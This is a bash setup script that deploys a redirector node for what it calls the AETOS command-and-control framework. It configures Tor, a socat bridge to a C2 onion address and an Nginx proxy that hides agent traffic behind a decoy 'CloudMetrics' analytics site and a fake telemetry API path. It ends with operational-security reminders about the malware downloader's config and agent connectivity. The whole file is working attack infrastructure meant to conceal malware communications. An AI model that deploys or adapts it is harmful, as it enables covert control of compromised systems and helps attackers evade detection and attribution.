#!/bin/bash
# ═══════════════════════════════════════════════════════════════════════════════
# AETOS Redirector — Automated Setup Script
# ═══════════════════════════════════════════════════════════════════════════════
# Deploys a redirector node on a fresh Debian/Ubuntu VPS.
# Sets up Nginx, Tor client, Let's Encrypt, and the socat bridge.
#
# Usage:
#   chmod +x setup_redirector.sh
#   sudo ./setup_redirector.sh --domain YOUR_DOMAIN --onion YOUR_C2_ONION_ADDRESS --email YOUR_EMAIL
#
# Prerequisites:
#   - Fresh Debian 12+ or Ubuntu 22.04+ VPS
#   - Domain pointing to this VPS IP
#   - Root access
# ═══════════════════════════════════════════════════════════════════════════════

set -euo pipefail

# ─── Colors ──────────────────────────────────────────────────────────────────

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; CYAN='\033[0;36m'; NC='\033[0m'
info()  { echo -e "${CYAN}[*]${NC} $1"; }
ok()    { echo -e "${GREEN}[+]${NC} $1"; }
warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
fail()  { echo -e "${RED}[-]${NC} $1"; exit 1; }

# ─── Argument Parsing ────────────────────────────────────────────────────────

DOMAIN=""
ONION_ADDR=""
EMAIL=""
C2_PORT=8443

while [[ $# -gt 0 ]]; do
    case "$1" in
        --domain) DOMAIN="$2"; shift 2 ;;
        --onion)  ONION_ADDR="$2"; shift 2 ;;
        --email)  EMAIL="$2"; shift 2 ;;
        --port)   C2_PORT="$2"; shift 2 ;;
        *) fail "Unknown argument: $1" ;;
    esac
done

[[ -z "$DOMAIN" ]]     && fail "Missing --domain argument"
[[ -z "$ONION_ADDR" ]] && fail "Missing --onion argument (C2 .onion address)"
[[ -z "$EMAIL" ]]      && fail "Missing --email argument (for Let's Encrypt)"

# Validate root
[[ $EUID -ne 0 ]] && fail "This script must be run as root"

info "Deploying AETOS Redirector"
info "  Domain:     ${DOMAIN}"
info "  C2 Onion:   ${ONION_ADDR}"
info "  C2 Port:    ${C2_PORT}"
echo ""

# ─── System Update ───────────────────────────────────────────────────────────

info "Updating system packages..."
export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get upgrade -y -qq
ok "System updated"

# ─── Install Dependencies ────────────────────────────────────────────────────

info "Installing dependencies..."
apt-get install -y -qq \
    nginx \
    tor \
    socat \
    certbot \
    python3-certbot-nginx \
    ufw \
    fail2ban \
    unattended-upgrades
ok "Dependencies installed"

# ─── Firewall Setup ──────────────────────────────────────────────────────────

info "Configuring firewall..."
ufw default deny incoming
ufw default allow outgoing
ufw allow ssh
ufw allow 80/tcp
ufw allow 443/tcp
ufw allow 8443/tcp
ufw --force enable
ok "Firewall configured"

# ─── Tor Client Configuration ────────────────────────────────────────────────

info "Configuring Tor client..."
cat > /etc/tor/torrc <<EOF
# AETOS Redirector Tor Client Configuration
SocksPort 127.0.0.1:9050
Log notice file /var/log/tor/notices.log

# Performance tuning
CircuitBuildTimeout 30
LearnCircuitBuildTimeout 0
NumEntryGuards 8

# DNS through Tor (optional)
DNSPort 5353
AutomapHostsOnResolve 1
EOF

systemctl restart tor
systemctl enable tor

# Wait for Tor to bootstrap
info "Waiting for Tor to bootstrap..."
sleep 10
if systemctl is-active --quiet tor; then
    ok "Tor client running"
else
    fail "Tor failed to start"
fi

# ─── Socat Bridge (Tor SOCKS → TCP) ──────────────────────────────────────────

info "Setting up socat bridge..."

# Create systemd service for the socat bridge
cat > /etc/systemd/system/aetos-bridge.service <<EOF
[Unit]
Description=AETOS Tor Bridge (socat)
After=tor.service
Requires=tor.service

[Service]
Type=simple
ExecStart=/usr/bin/socat TCP-LISTEN:18443,reuseaddr,fork SOCKS4A:127.0.0.1:${ONION_ADDR}:${C2_PORT},socksport=9050
Restart=always
RestartSec=5
User=nobody
Group=nogroup

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable aetos-bridge
systemctl start aetos-bridge
ok "Socat bridge active (127.0.0.1:18443 → ${ONION_ADDR}:${C2_PORT} via Tor)"

# ─── Cover Website ───────────────────────────────────────────────────────────

info "Deploying cover website..."
mkdir -p /var/www/cover_site
cat > /var/www/cover_site/index.html <<'COVERHTML'
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>CloudMetrics — Analytics Platform</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
               background: #f8fafc; color: #334155; line-height: 1.6; }
        .container { max-width: 960px; margin: 0 auto; padding: 60px 24px; }
        h1 { font-size: 36px; color: #1e293b; margin-bottom: 16px; }
        h2 { font-size: 24px; color: #475569; margin: 32px 0 12px; }
        p { color: #64748b; margin-bottom: 16px; max-width: 640px; }
        .hero { text-align: center; padding: 80px 0 40px; }
        .badge { display: inline-block; background: #e0f2fe; color: #0284c7;
                 padding: 4px 12px; border-radius: 100px; font-size: 12px;
                 font-weight: 600; margin-bottom: 16px; }
        .features { display: grid; grid-template-columns: repeat(3, 1fr); gap: 24px; margin: 40px 0; }
        .feature { background: white; padding: 24px; border-radius: 12px;
                   border: 1px solid #e2e8f0; }
        .feature h3 { font-size: 16px; margin-bottom: 8px; color: #1e293b; }
        .feature p { font-size: 14px; margin: 0; }
        footer { text-align: center; padding: 40px; color: #94a3b8; font-size: 13px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="hero">
            <span class="badge">v2.1.4</span>
            <h1>CloudMetrics</h1>
            <p style="margin: 0 auto;">Real-time analytics and telemetry platform for modern applications. 
               Monitor performance, track user engagement, and optimize your infrastructure.</p>
        </div>
        <div class="features">
            <div class="feature">
                <h3>Real-Time Analytics</h3>
                <p>Stream telemetry data with sub-second latency. Visualize metrics as they happen.</p>
            </div>
            <div class="feature">
                <h3>Smart Alerts</h3>
                <p>AI-powered anomaly detection with customizable alerting rules and escalation paths.</p>
            </div>
            <div class="feature">
                <h3>Enterprise Scale</h3>
                <p>Handle billions of events per day with our distributed processing pipeline.</p>
            </div>
        </div>
    </div>
    <footer>&copy; 2024 CloudMetrics Inc. All rights reserved.</footer>
</body>
</html>
COVERHTML
chown -R www-data:www-data /var/www/cover_site
ok "Cover website deployed"

# ─── Let's Encrypt SSL ───────────────────────────────────────────────────────

info "Obtaining SSL certificate..."

# Temporarily configure nginx for certbot
cat > /etc/nginx/sites-available/default <<EOF
server {
    listen 80;
    server_name ${DOMAIN};
    root /var/www/cover_site;

    location /.well-known/acme-challenge/ {
        root /var/www/certbot;
    }

    location / {
        return 301 https://\$host\$request_uri;
    }
}
EOF

mkdir -p /var/www/certbot
nginx -t && systemctl reload nginx

certbot certonly --webroot -w /var/www/certbot \
    -d "${DOMAIN}" \
    --email "${EMAIL}" \
    --agree-tos \
    --non-interactive \
    --quiet

if [ -f "/etc/letsencrypt/live/${DOMAIN}/fullchain.pem" ]; then
    ok "SSL certificate obtained"
else
    warn "SSL certificate not obtained — configure manually"
fi

# ─── Deploy Nginx Configuration ───────────────────────────────────────────────

info "Deploying Nginx redirector configuration..."

# Read the nginx.conf template and substitute values
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
if [ -f "${SCRIPT_DIR}/nginx.conf" ]; then
    sed "s|YOUR_DOMAIN|${DOMAIN}|g" "${SCRIPT_DIR}/nginx.conf" \
        > /etc/nginx/sites-available/aetos_redirector
else
    warn "nginx.conf template not found — using inline config"
    # Generate inline config...
    cat > /etc/nginx/sites-available/aetos_redirector <<NGINXEOF
upstream c2_backend {
    server 127.0.0.1:18443;
    keepalive 8;
}

server {
    listen 80;
    server_name ${DOMAIN};
    location /.well-known/acme-challenge/ { root /var/www/certbot; }
    location / { return 301 https://\$host\$request_uri; }
}

server {
    listen 443 ssl http2;
    listen 8443 ssl http2;
    server_name ${DOMAIN};

    ssl_certificate /etc/letsencrypt/live/${DOMAIN}/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/${DOMAIN}/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;
    ssl_prefer_server_ciphers on;
    server_tokens off;

    root /var/www/cover_site;
    index index.html;

    location / { try_files \$uri \$uri/ /index.html; }

    location /api/v2/telemetry/ {
        proxy_pass http://c2_backend;
        proxy_set_header Host "telemetry-service.local";
        proxy_set_header X-Real-IP "";
        proxy_set_header X-Forwarded-For "";
        proxy_set_header X-Agent-IP \$remote_addr;
        proxy_connect_timeout 30s;
        proxy_send_timeout 120s;
        proxy_read_timeout 120s;
    }

    location @fallback {
        default_type application/json;
        return 200 '{"status":"ok","version":"2.1.4"}';
    }
}
NGINXEOF
fi

# Enable site
ln -sf /etc/nginx/sites-available/aetos_redirector /etc/nginx/sites-enabled/
rm -f /etc/nginx/sites-enabled/default

# Test and reload
nginx -t && systemctl reload nginx
ok "Nginx redirector configuration deployed"

# ─── Fail2Ban ────────────────────────────────────────────────────────────────

info "Configuring Fail2Ban..."
cat > /etc/fail2ban/jail.local <<EOF
[DEFAULT]
bantime = 3600
findtime = 600
maxretry = 5

[sshd]
enabled = true

[nginx-http-auth]
enabled = true

[nginx-botsearch]
enabled = true
EOF
systemctl restart fail2ban
ok "Fail2Ban configured"

# ─── Cleanup ─────────────────────────────────────────────────────────────────

info "Cleaning up..."
apt-get autoremove -y -qq
apt-get clean

# ─── Summary ─────────────────────────────────────────────────────────────────

echo ""
echo -e "${GREEN}═══════════════════════════════════════════════════════════════${NC}"
echo -e "${GREEN}  AETOS Redirector Deployment Complete${NC}"
echo -e "${GREEN}═══════════════════════════════════════════════════════════════${NC}"
echo ""
echo "  Domain:        ${DOMAIN}"
echo "  HTTPS:         https://${DOMAIN}"
echo "  C2 Bridge:     127.0.0.1:18443 → ${ONION_ADDR}:${C2_PORT}"
echo ""
echo "  Services:"
echo "    Nginx:       $(systemctl is-active nginx)"
echo "    Tor:         $(systemctl is-active tor)"
echo "    Bridge:      $(systemctl is-active aetos-bridge)"
echo "    Fail2Ban:    $(systemctl is-active fail2ban)"
echo ""
echo "  Cover Site:    https://${DOMAIN}/"
echo "  Agent API:     https://${DOMAIN}/api/v2/telemetry/*"
echo ""
echo -e "${YELLOW}  OPSEC Reminders:${NC}"
echo "    - Update the redirector IP in the downloader's config.h"
echo "    - Test agent connectivity before deploying"
echo "    - Rotate this redirector periodically"
echo "    - Monitor /var/log/nginx/ for suspicious scanning"
echo ""
